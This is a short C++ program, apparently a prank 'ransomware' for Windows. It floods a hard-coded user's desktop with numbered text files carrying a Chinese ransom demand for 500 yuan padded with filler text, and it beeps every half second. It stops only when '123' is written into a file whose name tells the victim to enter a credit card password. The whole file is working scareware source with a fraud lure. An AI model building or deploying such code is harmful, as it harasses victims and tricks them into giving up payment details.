#include <iostream>
#include <fstream>
#include <string>
#include <Windows.h>

using namespace std;

void CreateFile(string *filePath1, int num) {
    //檔案1是否已存在
    ifstream inFile(*filePath1);
    if (inFile.is_open()) {
        //檔案1已存在，所以想創建檔案2
        string filePath2 = (*filePath1).substr(0, 30) + '_' + to_string(++num) + ".txt";
        CreateFile(&filePath2, num);
    }
    else {
        // 否則建立檔案一，否則建立檔案二......
        ofstream outFile(*filePath1);
        cout << *filePath1 << " has been created!" << endl;
        outFile << "number: " << num << endl;
        for (int i = 0; i < 10; i++) {
            outFile << "勒索病毒，必須支付500元贖金方可解鎖，否則將被文字淹沒，因何而發生？恩格斯說過一句發人省思的話，據我看來，現實主義的意思是，除細節的真實外，還要真實地再現典型環境中的典型人物。\n這讓我對於看待這個問題的方法有了巨大的改變。易卜生相信，偉大的事業，需要決心，能力，組織和責任感。這段話令我陷入了沈思。\n不要先入為主覺得勒索病毒，必須支付500元贖金方可解鎖，否則將被文字淹沒，很複雜，實際上，勒索病毒，必須支付500元贖金方可解鎖，否則將被文字淹沒，可能比你想的還要更複雜。\n那麼，李奧貝納告訴我們，我所享有的任何成就，完全歸因於對客戶與工作的高度責任感，不惜付出自我而成就完美的熱情，以及絕不容忍馬虎的想法，草率粗心的工作，與差強人意的作品。\n強烈建議大家把這段話牢牢記住。問題的關鍵究竟為何？想必大家都能了解勒索病毒，必須支付500元贖金方可解鎖，否則將被文字淹沒，的重要性。謹慎地來說，我們必須考慮到所有可能。\n       經過上述討論，領悟其中的道理也不是那麼的困難。對於一般人來說，勒索病毒，必須支付500元贖金方可解鎖，否則將被文字淹沒，究竟象徵著什麼呢？\n老子曾經提過，知人者智，自知者明。勝人者有力，自勝者強。但願諸位理解後能從中有所成長。\n";
        }
        outFile.close();
    }
}

void DeleteFile(const string& filePath) {
    // 刪除檔案
    remove(filePath.c_str());
}

bool ReadFile(const string& filePath) {
    // 讀取檔案
    ifstream inFile(filePath);
    if (inFile.is_open()) {
        string line;
        while (getline(inFile, line)) {
            cout << line << endl;
        }
        inFile.close();
        return true;
    }
    else {
        cout << "檔案無法開啟！" << endl;
        return false;
    }
}

int main() {
    string myFile = "C:\\Users\\Terry\\Desktop\\my_file_0";
    ofstream outFile("C:\\Users\\Terry\\Desktop\\DON'T DELET THIS!!!ENTER YOUR CREDIT CARD PASSWORD!!!.txt");
    outFile.close();
    ifstream inFile("C:\\Users\\Terry\\Desktop\\DON'T DELET THIS!!!ENTER YOUR CREDIT CARD PASSWORD!!!.txt");
    inFile.close();
    string password = "";
    while (password != "123") {
        CreateFile(&myFile, 0);
        cout << "\a" << endl;
        Sleep(500);
        inFile.open("C:\\Users\\Terry\\Desktop\\DON'T DELET THIS!!!ENTER YOUR CREDIT CARD PASSWORD!!!.txt");
        password = "";
        getline(inFile, password);
        inFile.close();
    }

    return 0;
}
